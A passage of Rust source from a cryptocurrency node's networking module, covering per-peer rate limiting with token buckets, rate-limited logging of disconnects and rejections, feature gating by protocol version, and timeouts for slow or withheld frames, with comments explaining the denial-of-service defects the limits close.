            crate::mempool::MempoolError::Validation(crate::validate::ValidationError::Policy(p))
                if crate::policy::is_unread_forfeit(p)
        )
}

/// Which of the transactions added since the first release a peer can read,
/// by the protocol version it announced. What it cannot, it takes for a
/// fault of ours: it is never offered it.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
struct Reads {
    /// Creates or spends a policy output.
    policies: bool,
    /// Registers a name.
    names: bool,
    /// Shows a policy that holds a `Forfeit`.
    forfeits: bool,
}

impl Reads {
    fn of(network: Network, version: u32) -> Reads {
        Reads {
            policies: follows_activation(network, version),
            names: reads_names(version),
            forfeits: reads_forfeits(network, version),
        }
    }

    fn everything(self) -> bool {
        self.policies && self.names && self.forfeits
    }

    /// Can such a peer read the pending transaction `txid`?
    fn pending(self, pool: &Mempool, txid: &Hash256) -> bool {
        (self.policies || !pool.touches_policy(txid))
            && (self.names || !pool.touches_names(txid))
            && (self.forfeits || !pool.touches_forfeits(txid))
    }

    /// Can it read `t`, pending or not?
    fn transaction(self, pool: &Mempool, t: &Transaction) -> bool {
        let creates = |f: fn(crate::sig::SchemeId) -> bool| t.outputs.iter().any(|o| f(o.scheme));
        (self.policies || !creates(|s| s == crate::sig::SchemeId::Policy))
            && (self.names || !creates(crate::sig::SchemeId::is_name))
            && (self.forfeits
                || !t
                    .inputs
                    .iter()
                    .any(|i| crate::policy::reveals_forfeit(&i.witness)))
            && self.pending(pool, &t.txid())
    }
}

/// What of a message a peer may receive: see [`for_peer`].
enum ForPeer {
    /// All of it, as it is: the common case, which copies nothing.
    Unchanged,
    /// Only this part of it.
    Part(Message),
    /// Nothing.
    Withheld,
}

/// `m` as peer `peer` may receive it.
///
/// A peer that does not follow the policy activation reads a policy output
/// as a malformed message and drops the link: it is never offered, nor
/// sent, a transaction that creates or spends one. The same for a name, and
/// for a policy that holds a `Forfeit`, with the peers that read neither.
fn for_peer(g: &Shared, peer: u64, m: &Message) -> ForPeer {
    let reads = g.peers.get(&peer).map_or(
        Reads {
            policies: false,
            names: false,
            forfeits: false,
        },
        |p| Reads::of(g.network, p.version),
    );
    // Three commands more of which an older node knows nothing.
    if matches!(
        m,
        Message::Seal(_) | Message::GetSeals(_) | Message::Seals(_)
    ) && !g.peers.get(&peer).is_some_and(|p| reads_seals(p.version))
    {
        return ForPeer::Withheld;
    }
    if reads.everything() {
        return ForPeer::Unchanged;
    }
    let withheld = |i: &InvItem| i.kind == InvKind::Tx && !reads.pending(&g.mempool, &i.hash);
    match m {
        Message::Tx(t) if !reads.transaction(&g.mempool, t) => ForPeer::Withheld,
        Message::Inv(items) if items.iter().any(withheld) => {
            let kept: Vec<InvItem> = items.iter().filter(|i| !withheld(i)).copied().collect();
            if kept.is_empty() {
                ForPeer::Withheld
            } else {
                ForPeer::Part(Message::Inv(kept))
            }
        }
        // Unknown commands to an older node, which would drop the link.
        Message::Reach(_) | Message::GetReach(_) if !reads.names => ForPeer::Withheld,
        _ => ForPeer::Unchanged,
    }
}

/// What became of a reach announcement ([`Node::accept_reach`]).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ReachVerdict {
    /// Verified, fresher than what was known: kept and relayed.
    Kept,
    /// Not checked or not kept, without blame: its key owns no name here
    /// (yet), it is not fresher, its date is off, or the budget is spent.
    Ignored,
    /// Its signature does not verify: whoever sent it forged it.
    Forged,
    /// Verified and fresher, but it came less than [`REACH_MIN_INTERVAL`]
    /// after the owner's last one: held back, kept and relayed once the
    /// spacing has passed ([`Node::promote_deferred_reach`]).
    Deferred,
}

/// See [`crate::validate::ValidationError::locally_unverifiable_scheme`].
pub fn locally_unverifiable_scheme(
    e: &crate::validate::ValidationError,
) -> Option<crate::sig::SchemeId> {
    e.locally_unverifiable_scheme()
}

/// Says it once per run, not at every block.
fn report_unverifiable_scheme(scheme: crate::sig::SchemeId) {
    static ALREADY: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
    if !ALREADY.swap(true, Ordering::Relaxed) {
        eprintln!(
            "warning: a block carries {} signatures that this binary cannot verify \
             (built without ML-DSA). The peer is not penalized and the block is not \
             adopted. Rebuild: cargo build --release",
            scheme.name()
        );
    }
}

/// Writes an inbound rejection to the log, at most once per minute.
///
/// A rejection used to be silent: the bootstrap node dropped the connection
/// without a word. But a rejection is also something an attacker can trigger
/// at will, by knocking in a loop; one line per rejection would give it a way
/// to flood the log. So we write the first one, then silently count the
/// following ones, and the next line says how many there were.
fn report_rejection(address: Option<SocketAddr>, reason: &str) {
    static LAST: AtomicU64 = AtomicU64::new(0);
    static SUPPRESSED: AtomicU64 = AtomicU64::new(0);
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let last = LAST.load(Ordering::Relaxed);
    if now.saturating_sub(last) < 60
        || LAST
            .compare_exchange(last, now, Ordering::Relaxed, Ordering::Relaxed)
            .is_err()
    {
        SUPPRESSED.fetch_add(1, Ordering::Relaxed);
        return;
    }
    let suppressed = SUPPRESSED.swap(0, Ordering::Relaxed);
    let who = address
        .map(|a| a.ip().to_string())
        .unwrap_or_else(|| "?".into());
    let more = if suppressed > 0 {
        format!(" (and {suppressed} other rejection(s) since the previous message)")
    } else {
        String::new()
    };
    eprintln!("  inbound connection from {who} rejected: {reason}{more}");
}

/// Why this node let a peer go, for the log ([`report_drop`]) and the
/// counters of [`Stats`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DropReason {
    /// Nothing came from it for [`MAX_SILENCE`].
    Silent,
    /// It did not finish its handshake in time ([`HANDSHAKE_TIMEOUT`]).
    Handshake,
    /// Bodies asked from it went overdue ([`MISCONDUCT_BODY_WITHHELD`]).
    Withholding,
    /// Its misconduct score reached [`BAN_THRESHOLD`], or a frame of its
    /// cannot be read or goes beyond its budget.
    Misconduct,
    /// A frame below [`MIN_FRAME_RATE`].
    SlowFrame,
}

impl DropReason {
    fn describe(self) -> &'static str {
        match self {
            DropReason::Silent => "silent",
            DropReason::Handshake => "handshake not finished",
            DropReason::Withholding => "withholding",
            DropReason::Misconduct => "misconduct",
            DropReason::SlowFrame => "frame too slow",
        }
    }
}

/// Disconnect reports written per minute for outbound peers, and as many for
/// inbound ones: see [`report_drop`].
pub const DROP_REPORTS_PER_MINUTE: u32 = 10;

/// The log line of a disconnect: who, which way, why.
fn drop_line(
    addr: SocketAddr,
    outbound: bool,
    version: u32,
    reason: DropReason,
    detail: &str,
) -> String {
    let way = if outbound { "outbound" } else { "inbound" };
    let protocol = match version {
        0 => "protocol not yet known".to_string(),
        v => format!("protocol {v}"),
    };
    format!(
        "  peer {addr} ({way}, {protocol}) disconnected: {} {detail}",
        reason.describe()
    )
}

/// Mebibytes, one decimal.
fn mib(bytes: usize) -> String {
    format!("{:.1}", bytes as f64 / (1024.0 * 1024.0))
}

/// The rate limit of disconnect reports, for one direction.
#[derive(Debug, Default)]
struct DropReports {
    /// Start of the current minute. On the monotonic clock: on the wall
    /// clock, stepped back by an hour, the minute lasted an hour, and no
    /// disconnect was said meanwhile.
    since: Option<Instant>,
    written: u32,
    /// Reports not written since the last one that was.
    suppressed: u64,
}

impl DropReports {
    /// Whether a report may be written at `now`, and if so how many were
    /// not written before it.
    fn admit(&mut self, now: Instant) -> Option<u64> {
        let minute_over = self.since.map_or(true, |since| {
            now.checked_duration_since(since)
                .map_or(true, |d| d >= Duration::from_secs(60))
        });
        if minute_over {
            self.since = Some(now);
            self.written = 0;
        }
        if self.written >= DROP_REPORTS_PER_MINUTE {
            self.suppressed += 1;
            return None;
        }
        self.written += 1;
        Some(std::mem::take(&mut self.suppressed))
    }
}

/// Whether a report of a disconnect of an `outbound` peer (or an inbound
/// one) may be written at `now`: each direction has its own allowance.
fn admit_report(reports: &mut [DropReports; 2], outbound: bool, now: Instant) -> Option<u64> {
    reports[usize::from(!outbound)].admit(now)
}

/// The disconnect reports of a node: the allowance of each direction
/// (outbound, then inbound), and the lines admitted and not yet written.
#[derive(Debug, Default)]
struct DropLog {
    reports: [DropReports; 2],
    /// Written by [`write_drop_reports`], with no lock of the node held:
    /// a write to a blocked standard error (a console paused by a selection,
    /// a pipe nobody reads) must never hold the node's lock. Bounded by the
    /// allowance; [`MAX_PENDING_DROP_REPORTS`] at most all the same.
    pending: Vec<String>,
}

/// Lines a node keeps waiting to be written, at most.
const MAX_PENDING_DROP_REPORTS: usize = 4 * DROP_REPORTS_PER_MINUTE as usize;

/// Writes the disconnect reports waiting in `stats`. Called with no lock of
/// the node held: by [`Node::disconnect`], which follows every disconnect
/// that is reported.
fn write_drop_reports(stats: &Stats) {
    let lines = std::mem::take(
        &mut stats
            .drop_log
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .pending,
    );
    for line in lines {
        eprintln!("{line}");
    }
}

/// Writes a disconnect for silence or misconduct to the log, and counts it.
/// The line waits in `stats` until [`write_drop_reports`]: this is called
/// with the node's lock held.
///
/// Up to 0.6.4 such disconnects were only counted (`peers_banned`), never
/// said: the 30-hour load test of 0.6.4 showed "N silent or withholding
/// peer(s) disconnected" a thousand times, and nothing told which peer, nor
/// why. A disconnect is also something an attacker can cause at will, so at
/// most [`DROP_REPORTS_PER_MINUTE`] lines are written per minute, the next
/// one saying how many were not; outbound and inbound peers each have their
/// own allowance, so that a flood of hostile inbound connections cannot hide
/// the loss of an entry point.
fn report_drop(
    stats: &Stats,
    addr: SocketAddr,
    outbound: bool,
    version: u32,
    reason: DropReason,
    detail: &str,
) {
    stats.count_drop(reason);
    let now = Instant::now();
    let mut log = stats.drop_log.lock().unwrap_or_else(|e| e.into_inner());
    if let Some(suppressed) = admit_report(&mut log.reports, outbound, now) {
        let more = if suppressed > 0 {
            let way = if outbound { "outbound" } else { "inbound" };
            format!(" (and {suppressed} other disconnect(s) of {way} peers not shown)")
        } else {
            String::new()
        };
        if log.pending.len() < MAX_PENDING_DROP_REPORTS {
            let line = drop_line(addr, outbound, version, reason, detail);
            log.pending.push(format!("{line}{more}"));
        }
    }
}

/// [`report_drop`] for `p`.
fn report_peer_drop(stats: &Stats, p: &Peer, reason: DropReason, detail: &str) {
    report_drop(stats, p.addr, p.outbound, p.version, reason, detail);
}

/// A peer whose misconduct score reached [`BAN_THRESHOLD`]: counted, and
/// said with the last thing it was charged for.
fn report_banned(stats: &Stats, p: &Peer, last: &str) {
    stats.peers_banned.fetch_add(1, Ordering::Relaxed);
    report_peer_drop(
        stats,
        p,
        DropReason::Misconduct,
        &format!("(score {}; last: {last})", p.ban_score),
    );
}

/// Verification budget a peer can consume right away, in signatures.
///
/// The bucket is now denominated in **signature verifications**, not in
/// transactions: verification is what costs, and a transaction carries as
/// many of them as it has inputs. The cap covers the largest possible valid
/// transaction — bounded by weight, on the order of a few hundred inputs — so
/// that no honest transaction is ever rejected for lack of budget: it drains
/// the bucket, then the bucket refills. See the rate below.
pub const TX_BUCKET_MAX: u64 = 512;

/// Below this number of inputs, a transaction rejected for lack of budget is
/// treated as a message flood (penalizable); above it, as a single large
/// request that may be honest (deferred without penalty). See the
/// `Message::Tx` arm.
pub const FLOOD_INPUT_THRESHOLD: u64 = 16;

/// Sustained rate of signature verifications granted to a peer, per second.
///
/// # The defect this closes, and its real size
///
/// A pushed transaction costs the receiver one post-quantum signature
/// verification **per input**, under the global lock. The previous note
/// claimed "sixteen milliseconds" per ML-DSA-87 verification; the actual
/// measurement (`sig` benchmark, on the test machine) is on the order of
/// **0.33 ms** — the note was fifty times too pessimistic. The danger does
/// not disappear for all that: nothing bounded the number of inputs of a
/// transaction (only weight bounds it, ~271 inputs for ML-DSA-87), and the
/// budget was counted in transactions, not in verifications. A transaction
/// with many inputs, or a flood of such transactions, therefore held the lock
/// far longer than one token per transaction suggested — red team 8b, second
/// campaign.
///
/// Now the bucket is debited in proportion to the inputs. At this rate, the
/// verification work a peer can impose is bounded to ~0.33 ms per unit, that
/// is a negligible fraction of a core, while an ordinary transaction (one or
/// two inputs) is still served unhindered.
///
/// Sixteen since 0.4.9, eight before. In the endurance test, an entry point
/// relaying three test wallets to another passed on nine payments a second, about
/// twelve verifications: more than one peer's budget, for a peer doing nothing
/// but its job. Sixteen covers that with room to spare, and still bounds what
/// one peer can impose to about five milliseconds of verification a second.
pub const TX_RATE_PER_SEC: u64 = 16;

/// Per-peer budget for payment-channel messages (one unit each): a burst, then
/// a steady rate. A channel update is at most three messages, so this is ample
/// for an active channel and still bounds a flood to a trickle.
///
/// Beyond it, a channel message is not dropped: the peer's read loop waits
/// for the budget before it reads on (`Node::wait_channel_budget`). Channel
/// messages are records of an encrypted session, numbered in order, and the
/// session never sends one twice: one dropped ended the session at the next,
/// or, the last of its exchange, was never missed at all, and its payment
/// stayed in flight until a restart. Eighty payments sent back to back
/// between two nodes on one machine did it every time (0.6.2).
pub const CHAN_BUCKET_MAX: u64 = 64;
pub const CHAN_RATE_PER_SEC: u64 = 16;

/// A malformed, oversized, or unsolicited channel message is misconduct of the
/// same order as a bad transaction.
pub const MISCONDUCT_CHANNEL: u32 = 20;

/// Inputs announced at most when the pool is offered to a peer, at the
/// handshake and every [`MEMPOOL_REBROADCAST`] (see
/// [`crate::mempool::Mempool::announcement`]).
///
/// A quarter of the receiving peer's budget ([`TX_BUCKET_MAX`]): fetching
/// everything announced can never pass for a flood, even on a link already
/// busy relaying.
pub const MEMPOOL_ANNOUNCE_INPUTS: u64 = TX_BUCKET_MAX / 4;

/// How often the node offers its pool again to its peers.
///
/// Ten minutes up to v0.4.8. In the endurance test, about forty payments
/// waited ten minutes after the queue had drained, while the blocks went out
/// almost empty: the miners had missed them while their pool was full, and
/// heard of them again only at the next offer. One block interval now. The
/// offer covers the whole pool ([`MEMPOOL_REOFFER_MAX_TXS`]); a peer that
/// holds a transaction does not ask for it again.
pub const MEMPOOL_REBROADCAST: Duration = Duration::from_secs(120);

/// Transactions requested from one peer and not yet received, at most. Fewer
/// in practice: a request is only made within the peer's budget.
pub const MAX_REQUESTED_TXS: usize = TX_BUCKET_MAX as usize;

/// Transactions remembered as refused until the next block. See
/// `Shared::rejected`.
pub const MAX_RECENT_REJECTS: usize = 20_000;

/// Blocks a full-pool refusal is remembered for. Past them the transaction is
/// worth one more download: a refusal that held only for a stale copy, or for
/// a pool that has since changed, does not keep it out for good.
pub const FULL_POOL_REFUSAL_BLOCKS: u64 = 6;

/// Announced transactions waiting, per peer, for its budget to refill before
/// they are requested. Sized to hold a re-offer of a full pool
/// ([`MEMPOOL_REOFFER_MAX_TXS`]), so that a node catching up never has to
/// drop part of what a peer offered and wait for the next round.
pub const MAX_ANNOUNCED_WAITING: usize = 9000;

/// Transactions re-offered to a peer on the periodic mempool broadcast and at
/// the handshake: the whole pool, capped so the inventory stays bounded (a
/// full pool is about eight thousand one hundred transactions). At thirty-six
/// bytes per identifier this is roughly three hundred kibibytes, once every
/// [`MEMPOOL_REBROADCAST`], to each peer.
pub const MEMPOOL_REOFFER_MAX_TXS: usize = 9000;

/// How long a transaction request is remembered. A peer that announced a
/// transaction and no longer has it never answers; its slot is freed.
pub const TX_REQUEST_MEMORY: Duration = Duration::from_secs(60);

/// How long after connecting a peer that was behind gets the pool offered.
///
/// Offered at the handshake, the pending transactions reached a node that
/// was still catching up: it could not find their inputs and refused them
/// all — measured on two local nodes, a fresh node got none of five. A minute
/// lets a node of today's testnet catch up; the ten-minute round covers a
/// slower one.
pub const MEMPOOL_OFFER_DELAY: Duration = Duration::from_secs(60);

/// Token bucket bounding how much snapshot data a peer can get served.
///
/// # The defect this closes
///
/// The other serving arms count their bytes; the snapshot arm counted
/// nothing. A peer that had passed the handshake could therefore request
/// **the same chunk** in a loop: each nine-byte request caused up to one
/// mebibyte to be copied, **under the global lock** — the one that is also
/// used to validate blocks. The ratio between the cost of the request and the
/// cost of the reply is what defines a denial-of-service vector.
///
/// A sustained rate of two mebibytes per second lets an honest newcomer
/// download its snapshot without trouble — it is an operation it only does
/// once — while reducing abuse to a trickle.
///
/// # Why the instant is a parameter
///
/// A hidden clock makes a rate rule impossible to test other than by
/// sleeping, hence poorly tested. Here the caller supplies the instant: the
/// tests control time, and the rule is checked exactly.
#[derive(Debug, Clone, Copy)]
pub struct TokenBucket {
    tokens: u64,
    last: Instant,
}

impl TokenBucket {
    pub fn new(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: SNAPSHOT_BUCKET_MAX,
            last: now,
        }
    }

    /// Allows `bytes` if the bucket contains them, and removes them. The
    /// bucket first refills in proportion to the elapsed time, without ever
    /// exceeding its capacity.
    pub fn allow(&mut self, bytes: u64, now: Instant) -> bool {
        self.allow_with(bytes, now, SNAPSHOT_BUCKET_MAX, SNAPSHOT_RATE_PER_SEC)
    }

    /// A transaction bucket: same rule, in units rather than bytes.
    pub fn for_transactions(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: TX_BUCKET_MAX,
            last: now,
        }
    }

    /// A compact announcement bucket: same rule, in unsolicited announcements.
    pub fn for_compact_announcements(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: CMPCT_BUCKET_MAX,
            last: now,
        }
    }

    /// A channel-message bucket: same rule, one unit per message.
    pub fn for_channel_messages(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: CHAN_BUCKET_MAX,
            last: now,
        }
    }

    /// A ping bucket: same rule, one unit per ping answered. See
    /// [`PING_BUCKET_MAX`].
    pub fn for_pings(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: PING_BUCKET_MAX,
            last: now,
        }
    }

    /// A reach-message bucket: same rule, one unit per announcement or
    /// request. See [`PEER_REACH_BUCKET_MAX`].
    pub fn for_reach_messages(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: PEER_REACH_BUCKET_MAX,
            last: now,
        }
    }

    /// Empties the bucket: what was granted beyond it is paid by waiting for
    /// it to refill.
    pub fn drain(&mut self, now: Instant) {
        self.tokens = 0;
        self.last = now;
    }

    /// Units the bucket holds now, refill included. Removes nothing.
    pub fn level(&self, now: Instant, max: u64, rate: u64) -> u64 {
        let elapsed = now.saturating_duration_since(self.last).as_millis() as u64;
        self.tokens
            .saturating_add(elapsed.saturating_mul(rate) / 1000)
            .min(max)
    }

    /// Would the bucket grant `cost` units now? Removes nothing.
    ///
    /// Used to decide on preliminary work done outside the lock — the proof
    /// of work of a compact announcement — without debiting the same
    /// announcement twice: the real debit remains the handler's, under the
    /// lock.
    pub fn available(&self, cost: u64, now: Instant, max: u64, rate: u64) -> bool {
        let mut copy = *self;
        copy.allow_with(cost, now, max, rate)
    }

    /// A `getdata` budget, in bytes served.
    pub fn for_getdata(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: GETDATA_BUCKET_MAX,
            last: now,
        }
    }

    /// Removes `cost` units, for a cost known only once the work is done,
    /// the work having been granted on a level above zero. What the level
    /// cannot cover is a debt: the refill starts again only once the rate has
    /// paid it, so the sustained rate holds whatever the size of each item.
    pub fn spend(&mut self, cost: u64, now: Instant, max: u64, rate: u64) {
        let level = self.level(now, max, rate);
        if level >= cost {
            self.tokens = level - cost;
            self.last = now;
        } else {
            let debt = cost - level;
            self.tokens = 0;
            self.last = now + Duration::from_millis(debt.saturating_mul(1000) / rate.max(1));
        }
    }

    /// How long until the bucket holds at least `need` units (capped at
    /// `max`): zero if it does now.
    pub fn ready_in(&self, now: Instant, max: u64, rate: u64, need: u64) -> Duration {
        let need = need.clamp(1, max);
        let level = self.level(now, max, rate);
        if level >= need {
            return Duration::ZERO;
        }
        // From when the refill runs again (now, or once a debt is paid), the
        // time to gain what is missing.
        let owed = self.last.saturating_duration_since(now);
        let missing = need - level;
        owed + Duration::from_millis(missing.saturating_mul(1000) / rate.max(1) + 1)
    }

    /// A bucket of received addresses: same rule, in addresses.
    pub fn for_addresses(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: ADDR_BUCKET_MAX,
            last: now,
        }
    }

    /// A header request bucket: same rule, in requests.
    pub fn for_header_requests(now: Instant) -> TokenBucket {
        TokenBucket {
            tokens: HEADERS_BUCKET_MAX,
            last: now,
        }
    }

    /// Allows `cost` units against a bucket of capacity `max` and a rate of
    /// `rate` per second.
    pub fn allow_with(&mut self, cost: u64, now: Instant, max: u64, rate: u64) -> bool {
        let units = cost;
        if self.has_with(units, now, max, rate) {
            self.tokens -= units;
            true
        } else {
            false
        }
    }

    /// Whether `cost` units are there, once the bucket refilled as in
    /// [`TokenBucket::allow_with`]; nothing is removed.
    pub fn has_with(&mut self, cost: u64, now: Instant, max: u64, rate: u64) -> bool {
        let elapsed = now.saturating_duration_since(self.last).as_millis() as u64;
        // The refill is computed in milliseconds: below a millisecond, we
        // credit nothing and do not move the marker, otherwise a burst of very
        // closely spaced requests would never credit anything.
        let gain = elapsed.saturating_mul(rate) / 1000;
        if gain > 0 {
            self.tokens = self.tokens.saturating_add(gain).min(max);
            self.last = now;
        }
        self.tokens >= cost
    }
}

/// Maximum time for a write to a peer.
///
/// Shorter than the read: a peer may legitimately stay silent for two
/// minutes, it cannot legitimately refuse to take in its bytes for thirty
/// seconds. Beyond that, the connection drops and propagation continues
/// without it.
pub const WRITE_TIMEOUT: Duration = Duration::from_secs(30);

pub fn magic_for(network: Network) -> [u8; 4] {
    match network {
        Network::Mainnet => NETWORK_MAGIC_MAINNET,
        _ => NETWORK_MAGIC_TESTNET,
    }
}

pub fn unix_now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

/// What this node last learned by calling its own onion service through
/// Tor, as a contact would (see the onion check of the wallet's node).
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub enum OnionCheck {
    /// Not checked since Tor last started: the service is being published,
    /// which takes a few minutes after a start or a wake.
    #[default]
    Starting,
    /// The last call went through.
    Answers,
    /// The last calls did not go through.
    Silent,
}

impl OnionCheck {
    /// The word the RPC answers.
    pub fn word(self) -> &'static str {
        match self {
            OnionCheck::Starting => "starting",
            OnionCheck::Answers => "reachable",
            OnionCheck::Silent => "unreachable",
        }
    }

    fn code(self) -> u8 {
        match self {
            OnionCheck::Starting => 0,
            OnionCheck::Answers => 1,
            OnionCheck::Silent => 2,
        }
    }

    fn from_code(c: u8) -> Self {
        match c {
            1 => OnionCheck::Answers,
            2 => OnionCheck::Silent,
            _ => OnionCheck::Starting,
        }
    }
}

/// What Tor brings a node, see [`Node::onion_status`].
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub struct OnionStatus {
    /// This node announces an onion service of its own.
    pub serving: bool,
    /// Onion names in the book.
    pub known: usize,
    /// Established connections to onion services.
    pub outbound: usize,
    /// Established inbound connections from the local Tor.
    pub inbound: usize,
    /// Whether the own onion service answered its last check.
    pub check: OnionCheck,
}

/// The origin of the clock the read loops share with the maintenance through
/// atomics: [`Rx`] stores milliseconds since it, plus one, so that zero means
/// "none". An hour before its first use where the system clock allows it, so
/// that a recent past can be stored too.
fn clock_origin() -> Instant {
    static ORIGIN: std::sync::OnceLock<Instant> = std::sync::OnceLock::new();
    *ORIGIN.get_or_init(|| {
        let now = Instant::now();
        now.checked_sub(Duration::from_secs(3600)).unwrap_or(now)
    })
}

/// How long a frame still being handled exempts its peer from the silence
/// and handshake rules, and from withholding charges: three times the
/// silence limit. The handler only waits for our lock, for budgets that
/// refill in seconds, and for room in the peer's queue; but a peer that fills
/// its queue and then takes one chunk just before each write timeout keeps
/// that last wait going for ever, and held a slot, a thread and four
/// mebibytes for as long as it liked. Past this, the peer is judged as if we
/// were reading, as 0.6.4 did.
fn busy_grace() -> Duration {
    max_silence() * 3
}

/// `t` as [`Rx`] stores it: never zero.
fn stamp(t: Instant) -> u64 {
    (t.saturating_duration_since(clock_origin()).as_millis() as u64).saturating_add(1)
}

/// The instant a stamp stands for; `None` for zero.
fn unstamp(ms: u64) -> Option<Instant> {
    match ms {
        0 => None,
        ms => clock_origin().checked_add(Duration::from_millis(ms - 1)),
    }
}

/// What a peer's read loop shows the maintenance of the frame still
/// arriving, without the node's lock.
///
/// # The defect this closes
///
/// Up to 0.6.4 a peer was judged alive only when a **whole** frame had been
/// read and handled. A block of 1.86 MiB arriving over a slow link for more
/// than [`MAX_SILENCE`] made an honest peer "silent" in the middle of the
/// transfer, and a body still arriving was charged as withheld. Worse, the
/// read loop reads nothing while it handles a frame — waiting for the lock,
/// for a serving budget, for room in the peer's queue — and that time of ours
/// was charged to the peer. In the 30-hour load test of 0.6.4 a hub dropped
/// its entry points over and over, and the network split for two hours.
#[derive(Default)]
struct Rx {
    /// When the last read left an incomplete frame in the buffer (a
    /// [`stamp`]); zero when the buffer holds no partial frame.
    partial_at: AtomicU64,
    /// From the moment a frame is parsed until its handler returns, when it
    /// was parsed (a [`stamp`]); zero otherwise: we are the one not reading.
    busy_since: AtomicU64,
    /// The block a frame in progress carries (`block`, `blocktxn`), once its
    /// first bytes are there, and when that frame started to arrive.
    body: Mutex<Option<(Hash256, Instant)>>,
    /// Moves the read loop's clock forward, for the tests of the floor.
    #[cfg(test)]
    skew_ms: AtomicU64,
}

impl Rx {
    /// The read loop's clock.
    fn now(&self) -> Instant {
        #[cfg(test)]
        let skew = self.skew_ms.load(Ordering::Relaxed);
        #[cfg(not(test))]
        let skew = 0;
        Instant::now() + Duration::from_millis(skew)
    }

    /// When bytes of an incomplete frame last arrived.
    fn partial_at(&self) -> Option<Instant> {
        unstamp(self.partial_at.load(Ordering::Relaxed))
    }

    fn set_busy(&self, busy: bool) {
        let at = if busy { stamp(Instant::now()) } else { 0 };
        self.busy_since.store(at, Ordering::Relaxed);
    }

    /// Whether a frame of this peer has been in our hands since less than
    /// [`busy_grace`] at `now`.
    fn is_busy(&self, now: Instant) -> bool {
        unstamp(self.busy_since.load(Ordering::Relaxed))
            .is_some_and(|t| now.saturating_duration_since(t) < busy_grace())
    }

    fn body(&self) -> Option<(Hash256, Instant)> {
        *self.body.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn set_body(&self, body: Option<(Hash256, Instant)>) {
        *self.body.lock().unwrap_or_else(|e| e.into_inner()) = body;
    }
}

/// The largest frame that can carry a block body: a block of
/// [`crate::consensus::MAX_BLOCK_SIZE`], and room for the frame's own fields.
/// A frame announcing more cannot be a body we asked for, and does not exempt
/// its sender from withholding charges ([`Rx`]).
pub const BODY_FRAME_MAX: usize = crate::consensus::MAX_BLOCK_SIZE + 64 * 1024;

/// How long a frame carrying a body we asked for exempts its sender from
/// withholding charges: three body timeouts, three minutes. A full block of
/// 1.86 MiB takes that long below 10.6 KiB a second, one of 4 MiB below
/// 23 KiB a second. Without a bound, a peer naming a requested body in a
/// frame announcing a few mebibytes, then dripping just above
/// [`MIN_FRAME_RATE`], escaped every charge for half an hour. Past it, the
/// sender is judged as before: charged only if it delivered nothing else.
fn body_transit_max() -> Duration {
    body_timeout() * 3
}

/// The block a frame carries, from its first bytes: a `block` begins with
/// its header, a `blocktxn` with the block's id. `None` for any other
/// command, while the bytes are not there yet, or for a frame announcing
/// more than [`BODY_FRAME_MAX`].
fn body_in_frame(buffer: &[u8]) -> Option<Hash256> {
    let length = buffer.get(16..20)?;
    let length = u32::from_le_bytes([length[0], length[1], length[2], length[3]]) as usize;
    if length > BODY_FRAME_MAX {
        return None;
    }
    let command = buffer.get(4..16)?;
    let payload = buffer.get(HEADER_LEN..)?;
    if command == b"block\0\0\0\0\0\0\0" {
        let header =
            crate::block::BlockHeader::decode(payload.get(..crate::block::BlockHeader::SIZE)?)
                .ok()?;
        Some(header.block_id())
    } else if command == b"blocktxn\0\0\0\0" {
        let mut id = [0u8; 32];
        id.copy_from_slice(payload.get(..32)?);
        Some(Hash256(id))
    } else {
        None
    }
}

/// Whether a frame that has been arriving for `age`, `bytes` of it so far,
/// is below [`MIN_FRAME_RATE`]: only once its age passes the silence limit.
fn frame_too_slow(age: Duration, bytes: usize) -> bool {
    age > max_silence() && (bytes as u128) * 1000 < age.as_millis() * u128::from(MIN_FRAME_RATE)
}

/// [`PING_AFTER`], [`MAX_SILENCE`] and [`BODY_TIMEOUT`], unless an audit
/// build's test shortened them ([`audit_set_timeouts`]).
fn ping_after() -> Duration {
    audit_timeout(0).unwrap_or(PING_AFTER)
}

fn max_silence() -> Duration {
    audit_timeout(1).unwrap_or(MAX_SILENCE)
}

fn body_timeout() -> Duration {
    audit_timeout(2).unwrap_or(BODY_TIMEOUT)
}

#[cfg(feature = "audit")]
static AUDIT_TIMEOUTS: [AtomicU64; 3] = [AtomicU64::new(0), AtomicU64::new(0), AtomicU64::new(0)];

#[cfg(feature = "audit")]
fn audit_timeout(which: usize) -> Option<Duration> {
    match AUDIT_TIMEOUTS[which].load(Ordering::Relaxed) {
        0 => None,
        ms => Some(Duration::from_millis(ms)),
    }
}

#[cfg(not(feature = "audit"))]
fn audit_timeout(_which: usize) -> Option<Duration> {
    None
}

/// Shortens [`PING_AFTER`], [`MAX_SILENCE`] and [`BODY_TIMEOUT`] for this
/// process, so that a test of a slow link runs in seconds. Audit builds only;
/// for a test binary of its own.
#[cfg(feature = "audit")]
pub fn audit_set_timeouts(ping_after: Duration, max_silence: Duration, body_timeout: Duration) {
    for (slot, d) in AUDIT_TIMEOUTS
        .iter()
        .zip([ping_after, max_silence, body_timeout])
    {
        slot.store((d.as_millis() as u64).max(1), Ordering::Relaxed);
    }
}

/// Connected peer.
struct Peer {
    addr: SocketAddr,
    /// Outgoing queue, drained by a thread of its own: no producer ever
    /// writes to the socket. See [`crate::outbox`].
    writer: Arc<Outbox>,
    /// What the read loop shows of a frame still arriving. See [`Rx`].
    rx: Arc<Rx>,
    /// True if **we** initiated this connection (outbound). An inbound
    /// connection is chosen by the other end; only outbound ones are chosen
    /// by us, from the address book, with its group diversity. Counting
    /// inbound ones toward the peer target would let an attacker fill our
